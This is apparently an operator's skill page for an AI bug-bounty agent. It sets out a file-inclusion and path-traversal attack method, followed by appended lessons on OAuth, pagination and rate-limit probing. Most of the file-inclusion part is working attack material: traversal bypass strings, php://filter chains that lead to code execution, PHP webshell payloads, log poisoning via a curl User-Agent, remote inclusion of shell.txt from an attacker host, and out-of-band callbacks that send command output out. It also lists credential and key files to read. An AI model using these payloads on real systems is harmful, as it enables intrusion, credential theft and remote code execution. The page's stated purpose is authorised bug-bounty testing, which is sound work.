> Operator's skill page, imported by Eva. The program rules in your brief, EVA's scope and approval gates come first; where this page says otherwise, follow the brief. Requests the gateway refuses stay refused.

# HUNT-LFI — Local / Remote File Inclusion & Path Traversal

## Crown Jewel Targets

LFI that reaches code execution is Critical. Pure file-read is High when it exposes secrets (`.env`, `wp-config.php`, private keys, cloud creds), Medium when it only reads non-sensitive files.

**Highest-value chains (in rough order of reliability in 2026):**
- **PHP filter-chain → RCE** — the modern default. A bare `php://filter` *file-read* primitive is upgraded to RCE with **no upload endpoint and no writable file** by chaining `iconv` conversions to forge an arbitrary PHP payload in-memory (Synacktiv, 2022). See the dedicated section below. This is the single most impactful thing to try and the most-missed.
- **Log poisoning → RCE** — inject PHP into an Apache/Nginx log (User-Agent / URL path), then include the log. Increasingly blocked by `open_basedir` and unreadable log perms, so verify the log is *readable* first.
- **PHP wrappers → source disclosure** — `php://filter/convert.base64-encode/resource=index.php` leaks source; read source to find more LFI sinks, secrets, and the include base path.
- **RFI → RCE** — when `allow_url_include=On`, `?file=http://OOB/shell.txt` pulls and executes remote code. Rare on modern configs but trivially Critical when present.
- **phar:// deserialization** — a crafted PHAR + any unserialize-on-metadata sink → object-injection RCE.
- **zip:// / data:// chains** and **session/upload poisoning** when filters block wrappers.

---

## OOB / Blind-LFI Confirmation Gate (Read First)

LFI is frequently **blind**: the included content is parsed/executed but never reflected, or the page swallows the file into a template you can't see. Do **not** claim LFI from indirect signals alone.

### What is NOT confirmation
- A different status code or error string for `../../etc/passwd` vs a normal value. The app may be string-matching `../` and returning a canned 403/500 without ever touching the filesystem.
- Your input **echoed back** inside an error message (e.g. `failed to open '/var/www/../../etc/passwd'`). That is the path *formatter*, not proof the file was read. A genuine read shows file **contents**, not your path.
- A page that "looks different." Reflected-input or WAF block pages produce diffs unrelated to a real read.

### What IS confirmation
- **Direct read:** actual file *contents* appear (real `root:x:0:0:` line, real PHP source after base64-decoding the filter output).
- **Blind read via OOB exfil:** use a php://filter or XXE-style chain whose payload performs a DNS/HTTP callback to your **Burp Collaborator** subdomain, or use an `expect://` / wrapper that triggers an outbound request. A unique-per-sink Collaborator hit (DNS + HTTP, with the server's source IP) proves the include ran.
- **Blind read via differential/timing:** include a file you *know* exists and is large (`/etc/passwd`) vs one that does not (`/etc/passwd_nope_<rand>`). Stable, repeatable response-length or latency delta = real filesystem access. Confirm with a third known-good path to rule out coincidence.

### Default workflow
1. Pick a **unique marker** target: prefer a file whose content you can fingerprint exactly (`/etc/passwd` → grep `^root:`). For blind, use a php://filter base64 read and decode — partial/truncated base64 still decodes to recognizable source.
2. Generate a sub-tagged Collaborator payload per sink (`lfi-page.<collab>`, `lfi-tpl.<collab>`) so callbacks identify which parameter fired.
3. Send, wait 30–120s, poll OOB.
4. Claim LFI **only** after a content match, a Collaborator callback, or a stable triple-confirmed timing/length delta. Echoed paths and lone status-code changes are retracted.

---

## Attack Surface Signals

### URL / Body Parameters
```
?page=  ?file=  ?path=  ?template=  ?view=  ?lang=  ?module=
?include=  ?doc=  ?load=  ?read=  ?content=  ?theme=  ?layout=
?component=  ?download=  ?img=  ?pdf=  ?report=  ?style=  ?dir=
JSON bodies: {"filename":...} {"template":...} {"path":...}
```

### Technology Stack Signals
| Signal | Vector |
|--------|--------|
| PHP (`X-Powered-By`, `.php`, PHPSESSID) | php:// filter-chain RCE, phar://, zip://, data:// |
| Apache/Nginx logs readable | Log poisoning → RCE (verify readability first) |
| Apache 2.4.49 / 2.4.50 (`Server:` banner) | CVE-2021-41773 / CVE-2021-42013 traversal → RCE |
| PHP-CGI on Windows (XAMPP, `php-cgi.exe`) | CVE-2024-4577 arg-injection → RCE |
| Java servlet (`/WEB-INF/`) | `WEB-INF/web.xml`, `classes/`, `application.properties` |
| Python Flask/Django | `/proc/self/environ`, `settings.py`, `SECRET_KEY` |
| Node.js file-serve / `res.sendFile`, `express.static` | path-traversal read, `require()` traversal |
| Windows IIS / .NET | `..\..\web.config`, `C:\Windows\win.ini`, machineKey |

---

## Step-by-Step Methodology

### Phase 1 — Identify Candidates
```bash
cat recon/$TARGET/urls.txt | gf lfi > recon/$TARGET/lfi-candidates.txt
grep -E "(\?|&)(page|file|path|template|view|lang|module|include|doc|load|read|content|download|img|pdf|report|dir)=" \
  recon/$TARGET/urls.txt
ffuf -u "https://$TARGET/FUZZ" -w ~/wordlists/lfi-paths.txt -mc 200,301,302
```

### Phase 2 — Path Traversal (read)
```bash
?file=../../../etc/passwd
?file=....//....//....//etc/passwd            # ../ stripping once → ....// survives
?file=..%2f..%2f..%2fetc%2fpasswd             # single URL-encode
?file=..%252f..%252f..%252fetc%252fpasswd     # double encode (decoded twice server-side)
?file=%2e%2e%2f%2e%2e%2fetc%2fpasswd          # encode dots too
?file=/etc/passwd%00.png                      # null byte — PHP < 5.3.4 only
?file=....\/....\/etc\/passwd                  # mixed slash
# Prefix-forced base (app prepends /var/www/): pad with extra ../, or absolute path if no prefix
# UTF-8 overlong: %c0%ae%c0%ae%2f  (legacy servers)
```
```bash
# Windows
?file=..\..\..\windows\win.ini
?file=..%5c..%5c..%5cwindows%5cwin.ini
?file=C:\inetpub\wwwroot\web.config
```

### Phase 3 — PHP Wrappers (source disclosure)
```bash
?file=php://filter/convert.base64-encode/resource=index.php   # decode base64 → source
?file=php://filter/read=string.rot13/resource=config.php
?file=php://filter/convert.base64-encode/resource=../app/Config.php
# Always base64-encode source reads: raw <?php ... ?> is parsed/swallowed and you see nothing.
```

### Phase 4 — PHP Filter-Chain → RCE (no upload, no writable file)
The modern flagship technique (Synacktiv, 2022). If you have a `php://`-capable LFI that *reads* a file, you can also *execute* attacker-chosen PHP. `iconv` charset conversions, chained inside `php://filter`, emit controlled bytes that prepend to the resource until a full `<?php ... ?>` payload is forged — then `include()` runs it. **No upload endpoint, no log access, no writable path required.**

```bash
# Generate the chain (public tool, no CVE — it abuses documented iconv behaviour):
#   git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET["c"]); ?>'
# Tool prints a long php://filter|convert.iconv.*|...|resource=php://temp string.
# Drop it into the sink:
?file=php://filter/convert.iconv.UTF8.CSISO2022KR|...<long-chain>...|convert.base64-decode/resource=php://temp&c=id
```
Notes / gotchas:
- Requires the include sink to accept the `php://filter` scheme (most LFI sinks calling `include`/`require`/`file_get_contents` on the param do).
- Payloads get **long** (10–50KB). If the param is length-capped or WAF-blocked on size, move it to a POST body, or use a minimal payload (`<?=`shorthand`?>`).
- For blind targets, set the chain payload to a Collaborator callback (`<?php file_get_contents("http://x.<collab>/".`id`);?>`) to confirm execution OOB.
- This works even when log poisoning fails (unreadable logs, `open_basedir`). Try it whenever you have a php:// filter read.

### Phase 5 — Code-Execution Wrappers (config prerequisites)
```bash
# data:// — executes inline; REQUIRES allow_url_include=On
?file=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id   # <?php system($_GET['c']);?>

# php://input — body is treated as the included resource; ALSO REQUIRES allow_url_include=On
#   POST ?file=php://input    body: <?php system($_GET['c']); ?>
#   (Same prerequisite as data://. Do NOT assume this works on default PHP config.)

# expect:// — direct command exec; requires the (rare) expect extension loaded
?file=expect://id
```

### Phase 6 — Remote File Inclusion (RFI)
RFI = the include target is a **remote URL**. Prerequisite: `allow_url_include=On` (and `allow_url_fopen=On`). Off by default on modern PHP, but still seen on legacy/misconfigured hosts.
```bash
# Host a payload you control, then:
?file=http://OOB-HOST/shell.txt          # shell.txt contains <?php system($_GET['c']); ?>
?file=https://OOB-HOST/shell.txt?
?file=ftp://OOB-HOST/shell.txt
# Detection without RCE: point at a Burp Collaborator HTTP URL. A callback (server IP) = the
# include fetched remotely → RFI confirmed even if execution is blocked. No callback = not RFI.
# Bypass appended extension (?file=$x.".php"): trailing ? or # to truncate, or ?file=http://OOB/shell
```

### Phase 7 — Log Poisoning → RCE
```bash
# Step 1: inject PHP into a log the include can read
curl -s "https://$TARGET/" -H "User-Agent: <?php system(\$_GET['c']); ?>"
# Step 2: include it (verify the log is readable first — read it plain before poisoning)
?file=../../../var/log/apache2/access.log&c=id
?file=../../../var/log/nginx/access.log&c=id
?file=/proc/self/fd/0&c=id                  # stdin fd (varies)
# Candidate logs: /var/log/apache2/access.log /var/log/httpd/access_log
#   /var/log/nginx/access.log /var/log/auth.log (SSH user poisoning) /proc/self/environ
```

### Phase 8 — Session / Upload Poisoning
```bash
# PHP session: set payload in a stored field (username/profile), then include the session file
?file=/var/lib/php/sessions/sess_<PHPSESSID>&c=id
?file=/tmp/sess_<PHPSESSID>&c=id
# phar:// object injection (needs an unserialize-on-metadata sink + any file upload):
?file=phar:///var/www/uploads/evil.jpg     # JPEG magic bytes prepended to a PHAR
# zip:// — archive containing the target, or a symlink to /etc/passwd
?file=zip:///var/www/uploads/a.zip%23path/inside.txt
```

### Phase 8b — Archive-extraction & image-processing sinks (no `?file=` needed)
Two LFI/traversal surfaces that are not query-parameter file reads:
- **Zip Slip / tar-symlink escape** — a server that untars/unzips a user-supplied archive follows `../../` entry names or embedded symlinks (tar preserves them) to read/write outside the extraction dir. Craft an archive entry named `../../../etc/cron.d/x`, or a symlink pointing at `/etc/passwd`; confirm by writing a unique canary outside the upload dir. Disclosed: reports/1439593, reports/733072, reports/822262.
- **ImageMagick coder read-sink** — image convert/thumbnail/avatar features read local files via MSL/MVG coders even with no file parameter: filename/label `label:@/etc/passwd`, or an MSL payload (`<image xlink:href="msl:/etc/passwd">`) plus `msl:`/`ephemeral:` pseudo-protocols (ImageTragick CVE-2016-3714 family). Disclosed: reports/1858574. Pairs with `hunt-file-upload`.

### Phase 9 — Automation (then manual-confirm everything)
```bash
ffuf -u "https://$TARGET/page.php?file=FUZZ" -w ~/wordlists/lfi.txt -mc all -fr "not found"
wfuzz -c -z file,/usr/share/wfuzz/wordlist/vulns/lfi.txt --hh <baseline-len> \
  "https://$TARGET/page.php?file=FUZZ"
dotdotpwn -m http -h $TARGET -o unix
# Burp: Intruder over the bypass table; Collaborator for blind/RFI confirmation.
```

---

## Named CVEs / Public Techniques (grounding)

Verified, correctly-attributed references for the patterns above:
- **PHP filter-chain to RCE** — Synacktiv research (2022); `php_filter_chain_generator`. Not a CVE; an abuse of documented `iconv` behaviour. The reason a bare file-read upgrades to Critical.
- **CVE-2021-41773** — Apache HTTP Server 2.4.49 path traversal (`%2e` in normalized path) → file read, and RCE when `mod_cgi` is enabled.
- **CVE-2021-42013** — Apache HTTP Server 2.4.50 incomplete fix for the above (double-encoded `%%32%65`) → traversal/RCE.
- **CVE-2024-4577** — PHP-CGI argument injection on Windows (Best-Fit encoding); reachable on XAMPP-style stacks, chains from file-serve to RCE.

> Grounding note: this skill is built from 31 disclosed LFI/path-traversal reports. When citing a specific HackerOne report in your write-up, link the exact report URL/ID you used — do **not** paraphrase a report ID from memory. A wrong ID is worse than none.

---

## Sensitive Files to Read
```
# Linux
/etc/passwd  /etc/hosts  /etc/shadow (rarely readable)
/proc/self/environ  /proc/self/cmdline  /proc/self/status
/var/www/html/.env  /var/www/html/config.php  /var/www/html/wp-config.php
/home/*/.ssh/id_rsa  /root/.ssh/id_rsa  /root/.bash_history
/var/www/html/app/config/parameters.yml   # Symfony
.git/config  .git/HEAD  composer.json  package.json
# App / cloud secrets
/proc/self/environ  ~/.aws/credentials  ~/.docker/config.json  /run/secrets/*
# Windows / .NET
C:\Windows\win.ini  C:\inetpub\wwwroot\web.config  ..\..\web.config
C:\Windows\System32\inetsrv\config\applicationHost.config
```

---

## Bypass Table

| Filter | Bypass |
|--------|--------|
| Strips `../` once | `....//` or `..../\` (re-forms `../` after strip) |
| URL-decodes once | `%252f` (double-encode `/`), `%252e` for dots |
| Decodes once, blocks `..` | Encode dots: `%2e%2e%2f` / overlong `%c0%ae` (legacy) |
| Appends `.php` to input | `?` or `#` truncation; null byte `%00` (PHP < 5.3.4) |
| Blocks `php://` scheme | try `PHP://`, `pHp://`, or `data://` / `expect://` |
| Prepends fixed base dir | enough `../` to escape; or absolute path if no base prepend |
| Blocks `/etc/passwd` literal | path-truncation, `/etc/./passwd`, `/etc//passwd` |
| WAF on long filter-chains | move chain to POST body / minimize payload |
| Windows | `..\..\..\windows\win.ini`, `..%5c..%5c` |

---

## Chain Table

| LFI primitive | Chain to | Impact |
|---------------|----------|--------|
| `php://filter` read | **filter-chain RCE (Phase 4)** | RCE with no upload — **Critical** |
| File read | `.env` / `config.php` / `wp-config.php` | DB creds, API keys → backend takeover |
| File read | `/proc/self/environ`, `~/.aws/credentials` | env secrets, cloud keys → SSRF/IAM pivot |
| Remote URL include | RFI (`allow_url_include`) | direct RCE — **Critical** |
| File read + upload | phar:// / log / session poison | RCE — **Critical** |
| Source disclosure | full app source | hardcoded secrets, new sinks, machineKey |

---

## Validation Discipline

**Direct-read proof (not a false positive):**
- Show real *contents*, not your echoed path. `/etc/passwd` must contain a literal `root:x:0:0:root:/root:` line. Diff the response against a known-good param value — the delta must be the file body, not a WAF/error page.
- For source reads, the **base64 must decode to valid PHP**. A garbage/empty decode = no real read.
- Rule out reflection: confirm the marker text is not simply your input bounced back. Request `/etc/passwd` and `/etc/passwd_<rand>` (non-existent) — only the real file returns content.

**Blind / OOB proof:**
- No reflection? Use a php://filter-chain or RFI payload that calls back to a **unique Burp Collaborator subdomain**. Require a DNS + HTTP hit with the server's source IP before claiming the include executed. Sub-tag per sink.
- Timing/length blind: triple-confirm a stable delta (known-large file vs missing file vs second known file). One-off deltas are noise — retract.

**Partial / truncated reads:**
- Templating may HTML-escape or cut the file. Use `php://filter/convert.base64-encode` so even a truncated read decodes to recognizable bytes; report exactly what you recovered, not what you assume is there.

**RCE proof:** show command output you control — `id` / `whoami` / `hostname` reflected, or an OOB callback from inside the executed payload (`curl http://<collab>/`). "The payload was accepted" is not RCE.

**Severity:**
- Non-sensitive file read: **Medium**
- File read exposing DB creds / API keys / private keys / cloud creds: **High**
- RCE via filter-chain / RFI / log / session / phar / CVE: **Critical**

<!-- 2026-12 P1-PHASE PART-2 LESSONS -->

## The P1-phase lessons, part 2 (2026-12-01) -- the count, the owner, the library, the hosted UI

**The page size is not the count.** A list that answers with a `statistics` block
(`{"pageSize": 5}`) and a `next` link has given you **one page**. A filed report's "5 objects"
was the **default page size**; the paged read showed **21 objects across 15 other principals**,
which made the prior report's own "**the lists are empty**" disclaimer false -- and correcting a
filed report's premise is a finding.

**The ownership filter is a per-person lookup.** `?owner=<email>` returns **that person's**
objects; the controls are the attacker's own address (**0**) and an address that does not exist
(**0**). A real address returning rows is an account-existence oracle over the directory.

**The role name states the intended scope.** `ROLE_..._OWN_ADMIN` means own-scoped; if the list
endpoint returns other principals' objects anyway, the defect is that the endpoint does not apply
the scope the role already implies -- a one-line, precise fix.

**A parameter name found in JavaScript is not a parameter.** Measured false positives: `file` in
the `xlsx` writer and in **wow.js**, `device_id` in the **Countly SDK**, `xml`/`url` as **Vuetify**
component props. A candidate parameter counts only when it is tied to a **request construction**.

**A literal string check on an obfuscated bundle is a false negative.** Obfuscator-style bundles
hide the credential in a rotated string array + custom-alphabet base64 + RC4. Decode it -- that
decode *is* the proof that no secret is needed.

**An `app_key` is a public identifier, not a credential.** Issue the same request **with and
without** it: identical answers mean it changes nothing.

**Your own malformed request is a void.** An IdP's hosted UI answers 400 until the full parameter
set is supplied; the corrected shape answers 200. And the hosted UI's own "Create account" link is
the cheapest proof of whether self-registration is enabled.

**A bare HTML 403 is the edge, not the application.** A structured JSON error is the app's own
verdict; a generic `403 Forbidden` page is a filter rejection that says nothing either way.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-2-lessons.md` in this skill folder. The ids:

`L-PAGINATION`, `L-CANONICALHOST`, `L-COUNTDIFF`, `L-OWNERSTR`, `L-OWNERPIVOT`, `L-OWNSCOPE`, `L-OBFUSCATED`, `L-LIBPARAM`, `L-PUBLICID`, `L-SCOPEBOUND`, `L-SAMESPREAD`, `L-CONTROLVOID`, `L-HOSTEDUI`, `L-EDGEDENY`, `L-COUNTPROOF`

<!-- 2026-12 P1-PHASE PART-3 LESSONS -->

## The P1-phase lessons, part 3 (2026-12-01) -- the OAuth route, the cookie, the IdP, the agent's gap

**The trailing-slash form of the same path is the perfect control.** `/login/callback` and
`/login/callback/` are the same application, the same host, the same client_id, the same
redirect_uri, one character apart -- so when they differ, the difference is a **choice on that
route**, not a routing artefact. Pair it with a sibling route that emits the parameters
correctly and the omission becomes a fixable root cause.

**The error-text order reveals what a callback checks.** `?code=X` -> 400, `?code=X&state=` -> 400,
`?code=X&state=anything` -> 401: the callback requires a **non-empty** `state` and then fails on
the code. It checks the **presence** of a `state`, never its value -- and an application that never
issued one has nothing to compare against, so the CSRF binding is **structurally absent**.

**Rule out the cookie-based binding before claiming the parameter is missing.** An app that omits
the OAuth `state` may set a `signature` cookie instead. Test the app's own cookie, its
percent-decoded form, a wrong one and none, against the cookie-less control: if none differs, the
cookie does not participate. (And a cookie value is only the part **before the first `;`** --
sending the attributes makes the test silently prove nothing.)

**Ask the IdP whether it cares.** Compare the client's own stateless authorize URL against the
same URL **plus** a state **plus** a PKCE challenge. If both are accepted identically, the
omission is entirely the application's. The IdP's first gate is usually a **session cookie** --
without it every form answers "cookie not found", which is a void, not a verdict.

**One void cell is reported as a void** -- not averaged in, not dropped silently, and not turned
into a second finding.

**An undemonstrated impact is stated in three places:** the severity line, a "why it is not rated
higher" section, and a "not claimed" list.

**A subagent's candidate is a hypothesis, and its matrix holds the gap.** Re-measure it yourself,
then ask **"what did it never try?"** -- here the callback matrix was entirely cookie-less, and
that untried case was the one alternative that would have refuted the finding.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-3-lessons.md` in this skill folder. The ids:

`L-SIBROUTE`, `L-STATEPRESENCE`, `L-SIGCOOKIE`, `L-COOKIEATTR`, `L-IDPACCEPTS`, `L-VOIDREPORTED`, `L-BOUNDARYSTATED`, `L-AGENTADJUDICATION`

<!-- 2026-12 P1-PHASE PART-4 LESSONS -->

## The P1-phase lessons, part 4 (2026-12-01) -- the config block, the generated client, the exact path

**The runtime config object is the app-s own map of itself.** A Vite build bakes its environment
into the bundle as ONE literal object, and it answers, without a single guess: the app-s own
first-party API base (the path an endpoint list does not contain), the identity provider-s realm,
the SPA-s client id, every feature flag, and the third-party keys. Find it by the ASSIGNMENT and
read that whole region -- it is often the only place the backend base appears, because the rest
of the bundle reaches it through a getter. **An application whose API base is in no endpoint list
is not an application with no API -- it is an application whose API was never looked up.**

**A generated API client enumerates the whole surface in one readable run.** One line per method,
each naming the path, the method and the body shape -- so it is complete, method-accurate,
body-typed, and it shows **which segment is the identifier** (the template literal /api/customer/${t}
names the customer id, i.e. the tenant scope). Read the region; do not reduce it to a set of strings.

**Probe the application-s own paths, not a guessed plural.** A sweep that guesses tries
/api/customers; the app calls /api/customer. And note the trailing slash: GET /backend is the SPA
catch-all, GET /backend/ is the API. That difference must not be flattened.

**A client-side boolean in the user slice is an authorisation surface, until proven otherwise** --
and when no token is obtainable, it is a LEAD WITH ITS REASON, not a finding.

**"No account" is a measurement.** The registration endpoint (200 = enabled, 400 = not), the
direct-access grant-s error text (invalid_grant = it ran, unauthorized_client = it is off,
invalid_client = that client does not exist here), and the master realm-s admin-cli grant. When
all three are closed, the whole authenticated class is a measured VOID -- not a gap.

**Two third-party credentials in one bundle must be judged separately.** A Mapbox pk. token whose
own metadata says usage:pk, and whose account lists answer 404, is a public identifier (VOID); a
tile-server key is judged by the service-s own answer with and without it. And a token published
BY AN IN-SCOPE APPLICATION for the purpose of being sent to a third-party API is probed by making
the application-s own outbound call -- read-only, the app-s own value, no state changed.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-4-lessons.md` in this skill folder. The ids:

`L-CONFIGBLOCK`, `L-GENERATEDCLIENT`, `L-EXACTPATH`, `L-FLAGNOTENFORCED`, `L-SELFREGOFF`

<!-- 2026-12 P1-PHASE PART-5 LESSONS -->

## The P1-phase lessons, part 5 (2026-12-01) -- the search API, the company key, the client-side minimum

**A client-side minimum is not a server-side minimum.** A search UI that refuses to fire below
three characters has two rules and only one of them is on the server -- so a ONE-character query
returns the whole matched corpus (90 documents, 628 585 bytes) with their full text, while the
client never makes that request. **Every limit the UI enforces is a limit to re-check at the API.**

**A parameter that names a tenant is a tenant pivot.** The component read it straight off the page
(`dataset.company`), so `category` IS the company -- and the API served TWO companies from one index
(two 200s, five 404s). **The server validates the category against a list; the list simply contains
every tenant.** The fix is one line: refuse every category except the deployment's own.

**The index may be a view of the published pages, and then it is not a finding** -- so the BROWSER
leg is mandatory for a client-rendered site (a GET answers 200 with a shell and the content arrives
by script).

**The disclosure is "the API is the only route", and it needs three things**: the API's own text
(verbatim, for an exact comparison), the rendered DOM of the document page on EVERY candidate URL
(including the page's own link, the trailing-slash and double-slash variants), **and THE CONTROL** --
the same browser, the same technique, the same host, one page later, on the host's OWN tenant's
document, which MUST render with its text present. **Without the control, "the page was empty" could
just mean "the browser did not render anything".**

**An integrity check must compare the right set of rows.** A file holding six rows (four candidate
URLs, an index page and a control) breaks a `len(rows) == 4` check, and a `max(bytes)` over all rows
compares the control against itself. **Split the rows by role first.**

**A name-space probe is a fixed list, never a loop** -- derived from the target's own naming -- and
the non-existent names are the control that proves the server is VALIDATING the parameter rather
than ignoring it.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-5-lessons.md` in this skill folder. The ids:

`L-QUERYMINIMUM`, `L-CATEGORYPIVOT`, `L-SEARCHISPUBLIC`, `L-SEARCHONLYWAY`, `L-ROWSPLIT`, `L-FIXEDLIST`

<!-- 2026-12 P1-PHASE PART-6 LESSONS -->

## The P1-phase lessons, part 6 (2026-12-01) -- the redirect_uri validation, the cross-client control, and the harness that must be able to say "unvalidated"

**The control must be a DIFFERENT CLIENT ON THE SAME ENDPOINT.** A `200` login page is what a
VALID request also produces, so one request against the subject proves nothing. The control is the
same realm, the same server, the same endpoint, the same request shape -- **only the `client_id`
changes** -- and it is a client whose registered URI you know: the built-in `account` client
**refuses** a bogus URI with a `400 "Invalid parameter: redirect_uri"`, while the subject client
**accepts** it. **And the control needs its own control**: the same `account` client with **its own**
registered URI must return the login page, or the `400` could be a broken probe.

**A permissive answer is only a finding when a near-identical request to a near-identical object is
refused.** The same shape as the existence control for a file read and the null control for an
injection pair. **One control, three classes.**

**A redirect-following client turns a `302` into a silent void.** `urllib.request.urlopen` follows
redirects by default, so a `302` to a host that does not resolve surfaces as **status 0** -- which
reads as "the endpoint is broken" and is really "your client followed the redirect" -- and the
request **leaves for the target**, which may be out of scope. Use an opener that refuses to follow:
`redirect_request` returns `None`. **Then every 3xx is data**: the `Location` is read and never
traversed, and **a `302` is a finding-shaped answer -- the redirect target is the payload.**

**The error text is not always in the body.** A `302` has an EMPTY body, so the message lives in the
`Location` header (`error_description=Missing+parameter%3A+code_challenge_method`). Search
`body + location`. And when the body is an HTML error page, **extract the message from the RENDERED
TEXT** -- a themed page puts it in a `<p>`, an attribute or a `<title>`, and the German theme says
*"Ungültiger Parameter: redirect_uri"* where the English one says *"Invalid parameter:
redirect_uri"*.

**The same page has different markers on different realms.** `passkeys.ftl` in one theme,
`kc-form-login` in another, `id="username"` in a third -- a detector that checks ONE marker
produces a false negative on a sibling realm, which reads exactly like "that one is fine". Detect
with several.

**A zero-printing harness must be proven able to print the positive.** "0 unvalidated clients" is
worthless until the same harness says the opposite on a case where the answer is KNOWN -- here
another report's already-filed finding: a second client, on the same identity provider, in a sibling
realm, already proved to accept any `redirect_uri`. **Every zero a harness prints must be backed by
a run of the same harness on a known-positive.**

**A token endpoint is a client-existence oracle, so a fixed list becomes an inventory.** A Keycloak
token endpoint answers `invalid_client` (the client does not exist), `unauthorized_client` (it
exists, the grant is not allowed) or `invalid_grant` (it exists and the grant ran). So a **fixed
list** of candidate client ids becomes a real client inventory without admin access -- and only the
clients that pass the existence test need the second, more expensive probe.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-6-lessons.md` in this skill folder. The ids:

`L-CROSSCLIENTCONTROL`, `L-LOGINPAGEISNOTVERDICT`, `L-NOREDIRECT`, `L-ERRLOCATION`, `L-THEMEDETECT`, `L-POSITIVECONTROL`, `L-TOKENASEXISTENCEORACLE`

<!-- 2026-12 P1-PHASE PART-7 LESSONS -->

## The P1-phase lessons, part 7 (2026-12-01) -- the two-stage session, the rate limiter as a state changer, and the app's own CSRF flow

**A `200` on the session route is not an authenticated session.** A login that answers `204` and
sets a cookie may only set a **validation session** (user id only) while every data route still
answers `401`. **Read the session-s own flags** (`is_authenticated`, `is_registered`, `role`,
`scope`) -- **not the status code** -- and **read the cookie names**, because they are the
architecture in one line.

**A `429` in one half of a pair voids the pair.** A differential measured across a server-state
change is not a differential: the first request answers `204`, the rate limiter fires, the second
answers `429` -- and the `429` reads exactly like "this address does not exist". **Measure the
limiter first, space the pair inside its window, INTERLEAVE it (A, B, A, B), and repeat it.** When
the window is longer than your time, the honest answer is a **VOID, not a negative**.

**The rate limiter tells you its own window.** A `429` with a `Retry-After: 504` is a measurement:
the limit is seven failed logins and an eight-minute window. And the decider for "is this endpoint
rate-limited?" is **the `429` itself** -- a lockout is a `401` with a lockout message and is a
DIFFERENT (and better) control. **The reportable defect is an endpoint with NO limit at all.**

**The app's own CSRF helper is the way past a global origin filter.** A filter that answers `403`
on EVERY `POST` proves nothing about the route. The application always ships its own way through:
**fetch the CSRF token, keep the cookies, send the token header and the `Origin`** -- and carry
**the same POST without the token** as the control.

**A bundle-s "parameters" are often a library-s option names** -- `html:` in select2 is a render
callback, `html`/`url` in DOMPurify are its configuration. **A candidate parameter counts only when
it is tied to a request construction.**

**An empty body to a REGISTRATION endpoint cannot create anything**, and its rejection names the
schema -- a free oracle. **And the registration route-s own payload is in the bundle**: read it,
do not guess it. **A field the client deliberately DROPS (here `affiliation`) is a field the server
must DERIVE** -- and that is where a mass-assignment test belongs.

The full lesson set is in `lessons-2026-12-01-the-p1-phase-part-7-lessons.md` in this skill folder. The ids:

`L-VALIDATIONSESSION`, `L-RATELIMITSTATE`, `L-RETRYAHEADER`, `L-RATELIMITDECIDER`, `L-APPCSREFFLOW`, `L-LIBPARAM`, `L-EMPTYBODYWRITE`
